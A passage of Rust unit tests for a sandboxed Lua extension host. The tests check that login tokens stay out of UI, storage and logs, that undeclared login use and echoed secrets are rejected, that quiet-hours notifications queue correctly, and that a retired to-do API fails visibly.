    assert!(transport.log.lock().unwrap().is_empty());
    assert_eq!(session.http_sends(), 0);
    assert!(!caption(&session, "five").contains(&token));

    let other = Scratch::new("login-other");
    write_tool(
        &other,
        &tool(
            "example.other",
            "\"http\", \"storage\"",
            r#"
[http]
domains = ["chatgpt.com"]

[[login]]
id = "chatgpt"
label = "登录"
file = "notes/missing.json"

[[login.fields]]
name = "token"
path = "token"
header = "Authorization"
prefix = "Bearer "

[login.request]
method = "GET"
url = "https://chatgpt.com/backend-api/wham/usage"

[[login.extract]]
name = "note"
path = "note"
type = "string"
"#,
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  login.fetch("chatgpt", function(result)
    local text = result.error or ""
    if result.values and result.values.note then
      text = text .. result.values.note
    end
    storage.set("seen", text)
    ui.text("out", text)
  end)
end
"#,
    );
    let saved = Rc::new(RefCell::new(
        std::collections::BTreeMap::<String, String>::new(),
    ));
    let saved_cb = Rc::clone(&saved);
    let transport = recorded(r#"{"note":"should-not-appear"}"#);
    let mut options = Options::default();
    options.transport = transport.clone();
    options.login_roots = Some(crate::login::LoginRoots { home: Some(home) });
    options.persist_storage = Some(Rc::new(move |entries| {
        *saved_cb.borrow_mut() = entries.clone();
        Ok(())
    }));
    let session = open_at(&other, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "登录已过期");
    assert!(!caption(&session, "out").contains("12.5"));
    assert!(!caption(&session, "out").contains("should-not-appear"));
    assert!(!caption(&session, "out").contains(&token));
    assert!(transport.log.lock().unwrap().is_empty());
    let stored = saved.borrow().clone();
    assert!(stored.values().all(|value| !value.contains(&token)));
    assert!(stored.values().all(|value| !value.contains("12.5")));

    let stranger = Scratch::new("login-stranger");
    write_tool(
        &stranger,
        &tool(
            "example.stranger",
            "\"http\"",
            r#"
[http]
domains = ["chatgpt.com"]

[[login]]
id = "other"
label = "别的"
file = "notes/auth.json"

[[login.fields]]
name = "token"
path = "token"
header = "Authorization"

[login.request]
method = "GET"
url = "https://chatgpt.com/backend-api/wham/usage"

[[login.extract]]
name = "note"
path = "note"
type = "string"
"#,
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  login.fetch("chatgpt", function(result)
    local text = result.error or ""
    if result.values and result.values.note then
      text = text .. result.values.note
    end
    ui.text("out", text)
  end)
end
"#,
    );
    let transport = recorded(r#"{"note":"leaked"}"#);
    let mut options = Options::default();
    options.transport = transport.clone();
    let session = open_at(&stranger, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "未授权");
    assert!(transport.log.lock().unwrap().is_empty());
    assert!(!caption(&session, "out").contains(&token));
    assert!(session.notices().iter().all(|note| note.text == "未授权"));
}

#[test]
fn login_extract_rejects_a_string_that_contains_the_file_secret() {
    crate::login::reset_login_cache_for_test();
    let token = future_access_token();
    let dir = Scratch::new("login-echo");
    let home = dir.join("home");
    std::fs::create_dir_all(home.join("notes")).unwrap();
    std::fs::write(
        home.join("notes").join("auth.json"),
        format!(r#"{{"token":"{token}"}}"#),
    )
    .unwrap();
    write_tool(
        &dir,
        &tool(
            "example.echo",
            "\"http\"",
            r#"
[http]
domains = ["chatgpt.com"]

[[login]]
id = "chatgpt"
label = "登录"
file = "notes/auth.json"

[[login.fields]]
name = "token"
path = "token"
header = "Authorization"
prefix = "Bearer "

[login.expires]
field = "token"
format = "jwt_exp"

[login.request]
method = "GET"
url = "https://chatgpt.com/backend-api/wham/usage"

[[login.extract]]
name = "note"
path = "note"
type = "string"
"#,
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  login.fetch("chatgpt", function(result)
    local text = result.error or ""
    if result.values then
      for key, value in pairs(result.values) do
        text = text .. key .. tostring(value)
      end
    end
    ui.text("out", text)
  end)
end
"#,
    );
    let transport = Arc::new(Recorded {
        log: Mutex::new(Vec::new()),
        status: 200,
        body: format!(r#"{{"note":"seen {token} tail","plan_type":"plus"}}"#),
    });
    let mut options = Options::default();
    options.transport = transport.clone();
    options.login_roots = Some(crate::login::LoginRoots { home: Some(home) });
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "数据无效");
    assert!(!caption(&session, "out").contains(&token));
    assert!(!caption(&session, "out").contains("plan_type"));
    assert!(
        session
            .notices()
            .iter()
            .all(|note| { note.text == "数据无效" && !note.text.contains(&token) })
    );
    let debug = format!("{:?}", transport.log.lock().unwrap()[0]);
    assert!(!debug.contains(&token), "{debug}");
}

#[test]
fn extension_notification_sends_immediately_without_todo_services() {
    let dir = Scratch::new("notify-plain");
    write_tool(
        &dir,
        &tool("example.notify", "\"notify\"", "", &text_widgets(&["out"])),
        r#"
function on_load()
  notify.send("扩展通知", "不带待办 launch")
end
"#,
    );
    let session = open_at(&dir, Options::default()).unwrap();
    session.on_load();
    assert!(session.deferred().is_empty());
    let popped = session.take_popped();
    assert_eq!(popped.len(), 1);
    assert_eq!(popped[0].title, "扩展通知");
    assert_eq!(popped[0].body, "不带待办 launch");
    assert!(session.take_popped().is_empty());
}

#[test]
fn extension_notifications_queue_during_quiet_hours_and_flush_once() {
    let dir = Scratch::new("notify-quiet");
    write_tool(
        &dir,
        &tool(
            "example.notify-quiet",
            "\"notify\"",
            "",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  notify.send("安静一", "第一条")
  notify.send("安静二", "第二条")
end

function on_click(id)
  if id == "after" then
    notify.send("恢复后", "第三条")
  elseif id == "again" then
    notify.send("再次安静", "第四条")
  end
end
"#,
    );
    let mut options = Options::default();
    options.quiet = true;
    let session = open_at(&dir, options).unwrap();
    session.on_load();
    assert!(session.take_popped().is_empty());
    assert_eq!(session.deferred().len(), 2);

    // 退出安静时段：排队消息一次补发并清空，后续消息立即弹出。
    session.set_quiet(false);
    let flushed = session.take_deferred();
    assert_eq!(flushed.len(), 2);
    assert_eq!(flushed[0].title, "安静一");
    assert_eq!(flushed[0].body, "第一条");
    assert_eq!(flushed[1].title, "安静二");
    assert_eq!(flushed[1].body, "第二条");
    assert!(session.take_deferred().is_empty());

    session.click("after");
    assert!(session.deferred().is_empty());
    let popped = session.take_popped();
    assert_eq!(popped.len(), 1);
    assert_eq!(popped[0].title, "恢复后");
    assert_eq!(popped[0].body, "第三条");

    // 再次进入安静时段：新消息重新排队，不立刻弹出。
    session.set_quiet(true);
    session.click("again");
    assert!(session.take_popped().is_empty());
    let requeued = session.deferred();
    assert_eq!(requeued.len(), 1);
    assert_eq!(requeued[0].title, "再次安静");
    assert_eq!(requeued[0].body, "第四条");
}

#[test]
fn legacy_todo_services_coexist_with_new_tools_and_never_succeed() {
    let legacy_dir = Scratch::new("legacy-todo");
    let legacy_manifest = tool(
        "example.legacy-todo",
        "\"todo.read\", \"todo.complete\", \"timer\", \"notify\", \"storage\"",
        "",
        &text_widgets(&["list_err", "complete_err", "stored", "tick"]),
    );
    let legacy_script = r#"
function on_load()
  local items, list_err = todo.list()
  ui.text("list_err", (items == nil and "nil:" or "val:") .. (list_err or ""))
  local ok, complete_err = todo.complete("todo-1")
  ui.text("complete_err", (ok == nil and "nil:" or "val:") .. (complete_err or ""))
  local saved = storage.set("k", "v")
  ui.text("stored", saved and (storage.get("k") or "") or "fail")
  notify.send("旧工具", "安静时段也照常生效")
  timer.every(30, function()
    ui.text("tick", "ran")
  end)
end
"#;
    write_tool(&legacy_dir, &legacy_manifest, legacy_script);

    let new_dir = Scratch::new("new-tool");
    let new_manifest = tool(
        "example.new-tool",
        "\"notify\", \"storage\", \"http\", \"secret\"",
        "[http]\ndomains = [\"api.example.com\"]\n\n[[secret]]\nid = \"api_key\"\nlabel = \"API 密钥\"\nheader = \"Authorization\"\nprefix = \"Bearer \"\n",
        &text_widgets(&["out", "stored"]),
    );
    let new_script = r#"
function on_load()
  local saved = storage.set("mode", "new")
  ui.text("stored", saved and (storage.get("mode") or "") or "fail")
  notify.send("新工具", "正常弹出")
  http.request({
    method = "GET",
    url = "https://api.example.com/status",
    secret = { id = "api_key" },
  }, function(res)
    ui.text("out", res.ok and res.body or (res.error or "err"))
  end)
end
"#;
    write_tool(&new_dir, &new_manifest, new_script);

    let legacy_staged = crate::package::inspect_path(&legacy_dir).expect("旧包应能识别");
    assert_eq!(
        crate::package::permission_lines(&legacy_staged.manifest),
        vec![
            "发送通知".to_string(),
            "读取你的待办（已停用）".to_string(),
            "完成你的待办（已停用）".to_string(),
            "保存这个工具自己的数据".to_string(),
            "定时刷新".to_string(),
        ]
    );
    let old_grant_json = r#"{"schemaVersion":1,"services":["notify","storage","timer","todo.complete","todo.read"],"domains":[],"post":false,"headers":[],"secrets":[],"logins":[]}"#;
    let decoded = crate::package::decode_grant(old_grant_json.as_bytes()).expect("旧授权可解码");
    assert!(decoded.allows(&legacy_staged.manifest));
    assert_eq!(
        crate::package::grant_lines(&decoded),
        crate::package::permission_lines(&legacy_staged.manifest)
    );

    let new_staged = crate::package::inspect_path(&new_dir).expect("新包应能识别");
    assert!(
        crate::package::Grant::from_manifest(&new_staged.manifest).allows(&new_staged.manifest)
    );

    // 旧包在安静时段运行：待办调用返回并提示停用，不静默成功；存储、定时器和安静时段延后通知仍正常。
    let mut legacy_opts = Options::default();
    legacy_opts.quiet = true;
    let legacy_session = open_at(&legacy_dir, legacy_opts).expect("旧工具应能打开");
    legacy_session.on_load();
    assert_eq!(caption(&legacy_session, "list_err"), "nil:待办接口已停用");
    assert_eq!(
        caption(&legacy_session, "complete_err"),
        "nil:待办接口已停用"
    );
    assert_eq!(caption(&legacy_session, "stored"), "v");
    assert_eq!(legacy_session.deferred().len(), 1);
    assert!(legacy_session.popped().is_empty());
    assert!(
        legacy_session
            .notices()
            .iter()
            .any(|notice| notice.text == crate::host::TODO_API_RETIRED)
    );
    assert_eq!(
        legacy_session.snapshot().status,
        crate::host::TODO_API_RETIRED
    );
    legacy_session.advance(30.0);
    assert_eq!(caption(&legacy_session, "tick"), "ran");
    legacy_session.set_quiet(false);
    legacy_session.on_load();
    assert_eq!(legacy_session.popped().len(), 1);

    // 新旧包并存：新工具的存储、通知、HTTP 和密钥完全不受影响。
    let secret_store = Rc::new(RefCell::new(MemorySecretStore::default()));
    secret_store
        .borrow_mut()
        .put("example.new-tool", "api_key", "secret-val")
        .unwrap();
    let transport = recorded("ok-body");
    let mut new_opts = Options::default();
    new_opts.store = secret_store;
    new_opts.transport = transport.clone();
    let new_session = open_at(&new_dir, new_opts).expect("新工具应能打开");
    new_session.on_load();
    assert_eq!(caption(&new_session, "stored"), "new");
    assert_eq!(caption(&new_session, "out"), "ok-body");
    assert_eq!(new_session.popped().len(), 1);
    assert_eq!(transport.log.lock().unwrap().len(), 1);
}

#[test]
fn partial_todo_declaration_keeps_unauthorized_boundary() {
    let dir = Scratch::new("partial-todo-auth");
    write_tool(
        &dir,
        &tool(
            "example.read-only-todo",
            "\"todo.read\"",
            "",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  local ok, err = todo.complete("x")
  ui.text("out", ok == nil and (err or "no-err") or "bad")
end
"#,
    );
    let session = open_at(&dir, Options::default()).unwrap();
    session.on_load();
    assert_eq!(session.snapshot().status, "未授权");

    let dir2 = Scratch::new("complete-only-todo");
    write_tool(
        &dir2,
        &tool(
            "example.complete-only-todo",
            "\"todo.complete\"",
            "",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  local items, err = todo.list()
  ui.text("out", items == nil and (err or "no-err") or "bad")
end
"#,
    );
    let session2 = open_at(&dir2, Options::default()).unwrap();
    session2.on_load();
    assert_eq!(session2.snapshot().status, "未授权");
}

#[test]
fn legacy_scripts_without_nil_guard_keep_retired_status_visible() {
    let len_dir = Scratch::new("legacy-len-no-guard");
    write_tool(
        &len_dir,
        &tool(
            "example.legacy-len",
            "\"todo.read\"",
            "",
            &text_widgets(&["out"]),
        ),
        "function on_load() local n = #todo.list() ui.text(\"out\", tostring(n)) end\n",
    );
    let len_session = open_at(&len_dir, Options::default()).unwrap();
    len_session.on_load();
    assert_eq!(len_session.snapshot().status, crate::host::TODO_API_RETIRED);
    assert!(
        len_session
            .notices()
            .iter()
            .any(|notice| notice.text.contains("脚本错误"))
    );
    assert_eq!(
        len_session
            .notices()
            .iter()
            .filter(|notice| notice.text == crate::host::TODO_API_RETIRED)
            .count(),
        1
    );

    let ipairs_dir = Scratch::new("legacy-ipairs-no-guard");
    write_tool(
        &ipairs_dir,
        &tool(
            "example.legacy-ipairs",
            "\"todo.read\"",
            "",
            &text_widgets(&["out"]),
        ),
        "function on_load() for _, it in ipairs(todo.list()) do ui.text(\"out\", it.title) end end\n",
    );
    let ipairs_session = open_at(&ipairs_dir, Options::default()).unwrap();
    ipairs_session.on_load();
    assert_eq!(
        ipairs_session.snapshot().status,
        crate::host::TODO_API_RETIRED
    );
    assert!(
        ipairs_session
            .notices()
            .iter()
            .any(|notice| notice.text.contains("脚本错误"))
    );
    assert_eq!(
        ipairs_session
            .notices()
            .iter()
            .filter(|notice| notice.text == crate::host::TODO_API_RETIRED)
            .count(),
        1
    );
    assert_eq!(caption(&ipairs_session, "out"), "");

    // 顶层直接触发时，错误文本同时保留「脚本错误」和「待办接口已停用」。
    let top_dir = Scratch::new("legacy-top-level");
    write_tool(
        &top_dir,
        &tool(
            "example.legacy-top",
            "\"todo.read\"",
            "",
            &text_widgets(&["out"]),
        ),
        "local n = #todo.list()\n",
    );
    let top_err = open_at(&top_dir, Options::default())
        .err()
        .expect("顶层 #nil 应报错");
    assert!(top_err.contains("脚本错误"), "{top_err}");
    assert!(top_err.contains(crate::host::TODO_API_RETIRED), "{top_err}");
}

#[test]
fn repeated_retired_calls_and_timers_stay_bounded_without_masking_other_errors() {
    let dir = Scratch::new("legacy-loop-timer");
    write_tool(
        &dir,
        &tool(
            "example.legacy-loop",
            "\"todo.read\", \"todo.complete\", \"timer\", \"storage\"",
            "",
            &text_widgets(&["out"]),
        ),
        r#"
function on_load()
  for j = 1, 2000 do
    local items, err = todo.list()
    assert(items == nil and err == "待办接口已停用")
  end
  for j = 1, 50 do
    local ok, err = todo.complete("t-" .. j)
    assert(ok == nil and err == "待办接口已停用")
  end
  storage.set("ok", "yes")
  ui.text("out", storage.get("ok") or "")
  timer.every(30, function()
    local n = #todo.list()
    ui.text("out", tostring(n))
  end)
end

function on_click(id)
  if id == "real_err" then
    error("independent")
  elseif id == "unauth" then
    todo.extra()
  elseif id == "timeout" then
    while true do end
  elseif id == "poll_clean" then
    local items, err = todo.list()
    assert(items == nil and err == "待办接口已停用")
  end
end
"#,
    );
    let session = open_at(&dir, Options::default()).unwrap();
    session.on_load();
    assert_eq!(caption(&session, "out"), "yes");
    assert_eq!(session.notices().len(), 1);
    assert_eq!(session.snapshot().status, crate::host::TODO_API_RETIRED);

    // 定时反复触发 #todo.list()：通知数保持有界且状态仍是「待办接口已停用」。
    for _ in 0..20 {
        session.advance(30.0);
    }
    assert_eq!(session.snapshot().status, crate::host::TODO_API_RETIRED);
    assert_eq!(session.notices().len(), 2);
    assert_eq!(
        session
            .notices()
            .iter()
            .filter(|notice| notice.text == crate::host::TODO_API_RETIRED)
            .count(),
        1
    );

    // 后续独立回调的真实错误不能被停用状态掩盖。
    session.click("real_err");
    assert!(
        session.snapshot().status.starts_with("脚本错误"),
        "{}",
        session.snapshot().status
    );

    // 干净处理 nil 返回的后续待办调用不应把刚出现的独立错误顶掉。
    session.click("poll_clean");
    assert!(
        session.snapshot().status.starts_with("脚本错误"),
        "{}",
        session.snapshot().status
    );

    // 未授权与超时仍正常上报。
    session.click("unauth");
    assert_eq!(session.snapshot().status, "未授权");

    session.click("timeout");
    assert!(
        session.snapshot().status.starts_with("脚本超时"),
        "{}",
        session.snapshot().status
    );
}
